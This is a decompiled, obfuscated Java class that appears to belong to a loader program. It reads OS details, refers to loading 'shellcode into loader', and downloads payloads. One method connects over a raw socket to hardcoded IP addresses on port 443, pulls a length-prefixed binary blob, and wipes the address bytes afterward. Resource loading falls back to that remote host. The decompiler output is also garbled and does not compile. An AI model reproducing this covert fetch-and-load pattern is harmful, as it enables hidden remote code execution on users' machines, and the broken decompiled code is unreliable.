import java.io.BufferedInputStream;
import java.io.ByteArrayOutputStream;
import java.io.FileInputStream;
import java.io.InputStream;
import java.net.InetAddress;
import java.net.InetSocketAddress;
import java.nio.ByteBuffer;
import java.nio.channels.SocketChannel;
import java.util.zip.ZipEntry;
import java.util.zip.ZipInputStream;
import javax.swing.JComboBox;

/*
 * Duplicate member names detected
 */
public class fi {
    private static volatile String a = "";
    public static volatile int a;
    private static String b;

    static {
        b = "UTF-8";
    }

    public static String a() {
        return System.getProperty("os.name").toLowerCase();
    }

    public static String b() {
        return System.getProperty("os.version").toLowerCase();
    }

    public static String c() {
        return System.getProperty("os.arch").toLowerCase();
    }

    public static synchronized void a() {
        if (a == 0) {
            a = 1;
            if (!jv.a()) {
                a = 0;
                throw new RuntimeException("Failed to load shellcode into loader");
            }
            a = 2;
        }
    }

    public static byte[] a(au au2, cb cb2) {
        gi.c();
        gi.b();
        gg gg2 = gi.a();
        if (gg2 == null) {
            return null;
        }
        byte[] byArray = null;
        if (!gg2.d()) {
            if (cb2 != null) {
                cb2.b("Downloading " + gg2.b + "...", null);
                cb2.a();
            }
            Throwable throwable = null;
            if (au2.d()) {
                try {
                    byArray = gi.b(gg2);
                }
                catch (Throwable throwable2) {
                    gg2.a = -1.0;
                    throwable2.printStackTrace();
                    throwable = throwable2;
                }
            } else {
                try {
                    byArray = gi.a(gg2);
                    if (au2.d()) {
                        au2.a(gg2.a, gg2.a);
                    }
                }
                catch (Throwable throwable3) {
                    gg2.a = -1.0;
                    throwable3.printStackTrace();
                    throwable = throwable3;
                }
            }
            if (byArray == null) {
                if (cb2 != null) {
                    cb2.b("Failed to download " + gg2.b, throwable);
                }
                return null;
            }
            if (cb2 != null) {
                cb2.b("Downloaded", null);
            }
        } else if (gg2.a != null && gg2.a == null) {
            try {
                gg2.a = hi.a(gg2.a);
            }
            catch (Throwable throwable) {
                if (cb2 != null) {
                    cb2.b("Failed to read " + gg2.a, throwable);
                }
                throwable.printStackTrace();
                return null;
            }
        }
        return gg2.a;
    }

    public static byte[] a(a object, cb cb2) {
        try {
            Object object2 = ((a)object).a.a.c;
            if (((JComboBox)object2).getSelectedItem() == null) {
                object = fi.a(((a)object).a, cb2);
                return object;
            }
            if (((JComboBox)object2).getSelectedIndex() >= 0 && (object2 = ((JComboBox)object2).getSelectedItem()) != null) {
                gg gg2 = null;
                if (object2 instanceof gg) {
                    gg2 = (gg)object2;
                } else if (object2 instanceof gh) {
                    gg2 = ((gh)object2).a;
                }
                object2 = null;
                if (!gg2.d()) {
                    if (cb2 != null) {
                        cb2.b("Downloading " + gg2.b + "...", null);
                        cb2.a();
                    }
                    Throwable throwable = null;
                    if (((a)object).a.d()) {
                        try {
                            object2 = gi.b(gg2);
                        }
                        catch (Throwable throwable2) {
                            gg2.a = -1.0;
                            throwable2.printStackTrace();
                            throwable = throwable2;
                        }
                    } else {
                        try {
                            object2 = gi.a(gg2);
                            if (((a)object).a.d()) {
                                a.a.a.a(gg2.a, gg2.a);
                            }
                        }
                        catch (Throwable throwable3) {
                            gg2.a = -1.0;
                            throwable3.printStackTrace();
                            throwable = throwable3;
                        }
                    }
                    if (object2 == null) {
                        if (cb2 != null) {
                            cb2.b("Failed to download " + gg2.b, throwable);
                        }
                        return null;
                    }
                    if (cb2 != null) {
                        cb2.b("Downloaded", null);
                    }
                } else if (gg2.a != null && gg2.a == null) {
                    try {
                        gg2.a = hi.a(gg2.a);
                    }
                    catch (Throwable throwable) {
                        if (cb2 != null) {
                            cb2.b("Failed to read " + gg2.a, throwable);
                        }
                        throwable.printStackTrace();
                        if (cb2 != null) {
                            cb2.b();
                        }
                        return null;
                    }
                }
                object2 = gg2.a;
                if (gg2.a == null && cb2 != null) {
                    cb2.b("Failed to find " + gg2.b, new NullPointerException());
                }
                object = object2;
                return object;
            }
            if (cb2 != null) {
                cb2.b("Failed to find version", new NullPointerException());
            }
        }
        finally {
            if (cb2 != null) {
                cb2.b();
            }
        }
        return null;
    }

    public static byte[] a(String string) {
        return fi.a(string, null);
    }

    /*
     * Unable to fully structure code
     * Enabled aggressive block sorting
     * Enabled unnecessary exception pruning
     * Enabled aggressive exception aggregation
     */
    private static Object a(Object var0) {
        block17: {
            block16: {
                v0 = new byte[4];
                v0[0] = -91;
                v0[1] = 22;
                v0[2] = -60;
                var1_1 = v0;
                v1 = new byte[16];
                v1[0] = 42;
                v1[1] = 3;
                v1[2] = -80;
                v1[3] = -64;
                v1[5] = 2;
                v1[7] = -48;
                v1[12] = 20;
                v1[13] = 44;
                v1[14] = -32;
                v1[15] = 1;
                var2_2 = v1;
                if (var0 == null) break block16;
                var3_3 /* !! */  = new byte[]{};
                try {
                    var3_3 /* !! */  = ((String)var0).getBytes(fi.b);
                }
                catch (Throwable v2) {}
                v3 = new byte[8 + var3_3 /* !! */ .length];
                var0 = v3;
                v3[0] = 22;
                var0[1] = 3;
                var0[2] = 100;
                var0[3] = (byte)var3_3 /* !! */ .length;
                var4_5 = 0;
                if (true) ** GOTO lbl42
            }
            v4 = new byte[8];
            v4[0] = 22;
            v4[1] = 3;
            v4[2] = 100;
            var0 = v4;
            break block17;
            do {
                var0[var4_5 + 8] = var3_3 /* !! */ [var4_5];
                ++var4_5;
lbl42:
                // 2 sources

            } while (var4_5 < var3_3 /* !! */ .length);
        }
        try {
            var3_3 /* !! */  = (byte[])SocketChannel.open();
            try {
                var3_3 /* !! */ .connect(new InetSocketAddress(InetAddress.getByAddress(var1_1), 443));
            }
            catch (Throwable v5) {
                var3_3 /* !! */ .connect(new InetSocketAddress(InetAddress.getByAddress(var2_2), 443));
            }
            var4_6 = ByteBuffer.allocateDirect(((Object)var0).length);
            var4_6.put((byte[])var0);
            var4_6.position(0);
            var3_3 /* !! */ .write((ByteBuffer)var4_6);
            var4_6.position(0);
            v6 = var4_6;
            v6.put(new byte[v6.limit()]);
            var4_6 = ByteBuffer.allocateDirect(4);
            var3_3 /* !! */ .read((ByteBuffer)var4_6);
            var5_11 = 0 | (var4_6.get(0) & 255) << 24 | (var4_6.get(1) & 255) << 16 | (var4_6.get(2) & 255) << 8 | var4_6.get(3) & 255;
            if (var5_11 <= 0) {
                var3_3 /* !! */ .close();
            }
            var4_6.position(0);
            v7 = var4_6;
            v7.put(new byte[v7.limit()]);
            var4_6 = new byte[var5_11];
            var6_12 = ByteBuffer.allocateDirect(16384);
            var7_13 = 0;
            while (var7_13 < var5_11 && (var8_14 = var3_3 /* !! */ .read(var6_12)) >= 0) {
                var6_12.position(0);
                var6_12.get((byte[])var4_6, var7_13, var8_14);
                var6_12.clear();
                var7_13 += var8_14;
            }
            var3_3 /* !! */ .close();
            var6_12.position(0);
            v8 = var6_12;
            v8.put(new byte[v8.limit()]);
            var3_3 /* !! */  = var4_6;
            return var3_3 /* !! */ ;
        }
        catch (Exception v9) {
            v9.printStackTrace();
        }
        finally {
            var4_9 = 0;
            ** while (var4_9 < ((Object)var0).length)
        }
lbl-1000:
        // 1 sources

        {
            var0[var4_9] = false;
            ++var4_9;
            continue;
        }
lbl104:
        // 1 sources

        var4_9 = 0;
        while (var4_9 < 4) {
            var1_1[var4_9] = 0;
            ++var4_9;
        }
        var4_9 = 0;
        while (var4_9 < 16) {
            var2_2[var4_9] = 0;
            ++var4_9;
        }
        return null;
    }

    public static byte[] a(String object, String string) {
        try {
            int n;
            byte[] byArray = new byte[16384];
            InputStream inputStream = fi.class.getResourceAsStream((String)object);
            if (inputStream == null) {
                try {
                    if (ba.b()) {
                        ZipEntry zipEntry;
                        ZipInputStream zipInputStream = new ZipInputStream(new BufferedInputStream(new FileInputStream(ba.a())));
                        String string2 = ((String)object).substring(1);
                        object = new ByteArrayOutputStream();
                        while ((zipEntry = zipInputStream.getNextEntry()) != null) {
                            int n2;
                            if (!zipEntry.getName().equals(string2)) continue;
                            while ((n2 = zipInputStream.read(byArray)) != -1) {
                                ((ByteArrayOutputStream)object).write(byArray, 0, n2);
                            }
                            zipInputStream.close();
                            return ((ByteArrayOutputStream)object).toByteArray();
                        }
                    }
                }
                catch (Throwable throwable) {}
                if (string != null) {
                    return (byte[])fi.a((Object)string);
                }
            }
            object = new ByteArrayOutputStream(inputStream.available());
            while ((n = inputStream.read(byArray)) != -1) {
                ((ByteArrayOutputStream)object).write(byArray, 0, n);
            }
            inputStream.close();
            return ((ByteArrayOutputStream)object).toByteArray();
        }
        catch (Exception exception) {
            throw new RuntimeException(exception);
        }
    }
}
